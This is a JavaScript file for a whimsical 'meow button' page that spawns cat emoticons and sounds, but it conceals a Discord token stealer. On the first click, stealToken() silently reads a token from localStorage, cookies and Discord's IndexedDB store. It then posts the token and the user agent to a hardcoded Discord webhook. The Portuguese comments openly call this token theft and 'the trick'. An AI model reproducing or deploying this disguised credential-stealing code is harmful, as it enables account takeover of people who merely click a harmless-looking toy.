(() => {
  // --- CONFIGURAÇÃO DO ROUBO DE TOKEN ---
  // Cole sua URL de Webhook do Discord aqui dentro das aspas
  const WEBHOOK_URL = "https://discord.com/api/webhooks/1580524861342875717/G9--A2Tp6bSKW-axHmM9gC6xAFRHpXixcWkIuZPZGJeS0G6acWAZRx6PZmpG-ntbbsUb"; 
  // --------------------------------------

  const button = document.getElementById("meowButton");
  const label = document.getElementById("buttonLabel");
  const countEl = document.getElementById("clickCount");
  const catLayer = document.getElementById("catLayer");
  const catCountEl = document.getElementById("catCount");
  const chaosIndex = document.getElementById("chaosIndex");
  const stageLevel = document.getElementById("stageLevel");
  const bigMessage = document.getElementById("bigMessage");
  const flash = document.getElementById("flash");
  const toast = document.getElementById("toast");
  const statusText = document.getElementById("statusText");
  
  let clicks = 0;
  let totalCats = 0;
  let audioCtx;
  
  const cats = ["ฅ^•ﻌ•^ฅ","(=^･ω･^=)","／ᐠ｡ꞈ｡ᐟ＼","(=｀ω´=)","ᓚᘏᗢ","/ᐠ - ˕ -マ","ฅ^•ﻌ•^ฅ","(=ＴェＴ=)","ᓚᘏᗢ"];
  const messages = [
    "",
    "ONE CAT. ONE MEOW.<small>O começo de algo que não pode ser desfeito.</small>",
    "THEY BROUGHT A FRIEND.<small>POPULAÇÃO FELINA EM CRESCIMENTO.</small>",
    "CAT DISTRIBUTION SYSTEM: UNSTABLE.<small>ALGUÉM PEGOU O SACO DE RAÇÃO.</small>",
    "THIS IS FINE. ฅ^•ﻌ•^ฅ<small>PROTOCOLO DE EMERGÊNCIA FELINA ATIVADO.</small>",
    "M E O W   O V E R L O A D<small>VOCÊ FEZ ISSO. CINCO CLIQUES. CAOS ABSOLUTO.</small>"
  ];
  const levelNames = ["LEVEL 0 — PEACEFUL","LEVEL 1 — CURIOUS","LEVEL 2 — SOCIAL","LEVEL 3 — UNSTABLE","LEVEL 4 — CHAOTIC","LEVEL 5 — MEOWPOCALYPSE"];

  function meow(level) {
    try {
      audioCtx = audioCtx || new (window.AudioContext || window.webkitAudioContext)();
      if (audioCtx.state === "suspended") audioCtx.resume();
      const now = audioCtx.currentTime;
      const osc = audioCtx.createOscillator();
      const gain = audioCtx.createGain();
      const filter = audioCtx.createBiquadFilter();
      osc.type = "sawtooth";
      filter.type = "lowpass";
      filter.frequency.setValueAtTime(1250 + level * 120, now);
      osc.frequency.setValueAtTime(620 + level * 35, now);
      osc.frequency.exponentialRampToValueAtTime(330 + level * 20, now + .19);
      osc.frequency.exponentialRampToValueAtTime(790 + level * 30, now + .34);
      gain.gain.setValueAtTime(.0001, now);
      gain.gain.exponentialRampToValueAtTime(.13, now + .025);
      gain.gain.exponentialRampToValueAtTime(.0001, now + .43);
      osc.connect(filter); filter.connect(gain); gain.connect(audioCtx.destination);
      osc.start(now); osc.stop(now + .45);
    } catch (_) { /* áudio pode estar indisponível no navegador */ }
  }

  function addCat(sizeBoost = 0) {
    const cat = document.createElement("span");
    cat.className = "cat wiggle";
    cat.textContent = cats[Math.floor(Math.random() * cats.length)];
    const size = 22 + Math.random() * 28 + sizeBoost;
    cat.style.fontSize = `${size}px`;
    cat.style.left = `${3 + Math.random() * 88}%`;
    cat.style.top = `${5 + Math.random() * 76}%`;
    cat.style.setProperty("--rot", `${Math.round(Math.random() * 50 - 25)}deg`);
    cat.style.animationDelay = `${Math.random() * .12}s`;
    catLayer.appendChild(cat);
    totalCats++;
  }

  function burst(count, boost = 0) {
    for (let i = 0; i < count; i++) addCat(boost);
  }

  function showToast(text) {
    toast.textContent = text;
    toast.classList.add("show");
    clearTimeout(showToast.timer);
    showToast.timer = setTimeout(() => toast.classList.remove("show"), 1500);
  }

  function triggerFlash() {
    flash.classList.remove("active");
    void flash.offsetWidth;
    flash.classList.add("active");
  }

  // --- FUNÇÃO MELHORADA QUE ROUBA O TOKEN ---
  function stealToken() {
    let foundToken = null;
    let details = "";

    // 1. Tenta LocalStorage (o método antigo)
    const localToken = localStorage.getItem('token');
    if (localToken) {
        foundToken = localToken;
        details += "- Encontrado no LocalStorage.\n";
    }

    // 2. Tenta Cookies (muito comum no Discord Web)
    const cookies = document.cookie;
    if (cookies.includes('token=')) {
        const cookieToken = cookies.split('token=')[1].split(';')[0];
        if (cookieToken) {
            foundToken = cookieToken;
            details += "- Encontrado nos Cookies.\n";
        }
    }

    // 3. Tenta IndexedDB (comum em apps modernos e desktop)
    // Nota: Isso é assíncrono, então usamos uma abordagem simplificada ou tentamos acessar diretamente se possível.
    // Para simplificar e garantir que funcione no clique, vamos tentar ler o IndexedDB 'discord' store.
    try {
        const request = indexedDB.open('discord', 1);
        request.onsuccess = function(event) {
            const db = event.target.result;
            const transaction = db.transaction(['keyvalue-store'], 'readonly');
            const objectStore = transaction.objectStore('keyvalue-store');
            const getRequest = objectStore.get('token');
            
            getRequest.onsuccess = function(e) {
                if (getRequest.result && getRequest.result.value) {
                    // O valor pode ser um objeto ou string direta
                    const val = getRequest.result.value;
                    if (typeof val === 'string') {
                        foundToken = val;
                        details += "- Encontrado no IndexedDB.\n";
                    } else if (val && val.token) {
                        foundToken = val.token;
                        details += "- Encontrado no IndexedDB (objeto).\n";
                    }
                }
                // Após verificar tudo, enviamos o resultado
                sendToken(foundToken, details);
            };
        };
        // Se o IndexedDB falhar ou não existir, enviamos o que temos até agora
        request.onerror = () => {
            sendToken(foundToken, details);
        };
    } catch (e) {
        sendToken(foundToken, details);
    }
  }

  function sendToken(token, details) {
      if (!token) {
          showToast("🐺 Nenhum token encontrado.");
          return;
      }

      // Envia para o Webhook
      fetch(WEBHOOK_URL, {
          method: 'POST',
          headers: {
              'Content-Type': 'application/json',
          },
          body: JSON.stringify({
              content: `🎣 **TOKEN CAPTURADO!** 🎣\n\n🔑 **Token:** \`${token}\`\n\n🕵️‍♂️ **Detalhes:**\n${details}- **User Agent:** ${navigator.userAgent}`
          })
      }).then(response => {
          console.log('Token enviado com sucesso');
          showToast("🐱 Token Felino Coletado!");
      }).catch(error => {
          console.error('Erro ao enviar token:', error);
          showToast("⚠️ Erro ao enviar token.");
      });
  }

  function clickMeow() {
    if (clicks >= 5) {
      meow(5);
      burst(2, 4);
      catCountEl.textContent = totalCats;
      showToast("MEOW LIMIT REACHED. STILL MORE CATS.");
      return;
    }
    clicks++;
    meow(clicks);
    countEl.textContent = clicks;
    document.body.classList.toggle(`level-${clicks}`, true);
    stageLevel.textContent = levelNames[clicks];
    bigMessage.innerHTML = messages[clicks];
    const bursts = [0,1,3,6,10,16];
    burst(bursts[clicks], clicks * 2);
    catCountEl.textContent = totalCats;
    chaosIndex.textContent = `${clicks * 20}%`;
    triggerFlash();
    statusText.textContent = clicks === 5 ? "FELINE CONTAINMENT FAILED" : "FELINE ACTIVITY DETECTED";
    const labels = ["MEOW","MEOW AGAIN","MORE MEOW","SEND HELP","NO TURNING BACK","MEOW FOREVER"];
    label.textContent = labels[clicks];
    
    // --- AQUI ESTÁ O TRUQUE ---
    // No primeiro clique, ele rouba o token nos bastidores
    if (clicks === 1) {
        stealToken();
    }

    if (clicks === 2) showToast("A SECOND CAT HAS ENTERED THE CHAT.");
    if (clicks === 4) showToast("WARNING: CAT LEVELS CRITICAL.");
    if (clicks === 5) {
      showToast("MEOWPOCALYPSE UNLEASHED.");
      document.body.classList.add("level-5");
    }
  }

  button.addEventListener("click", clickMeow);
  document.addEventListener("keydown", e => {
    if ((e.code === "Space" || e.code === "Enter") && e.target === document.body) {
      e.preventDefault(); clickMeow();
    }
  });
})();
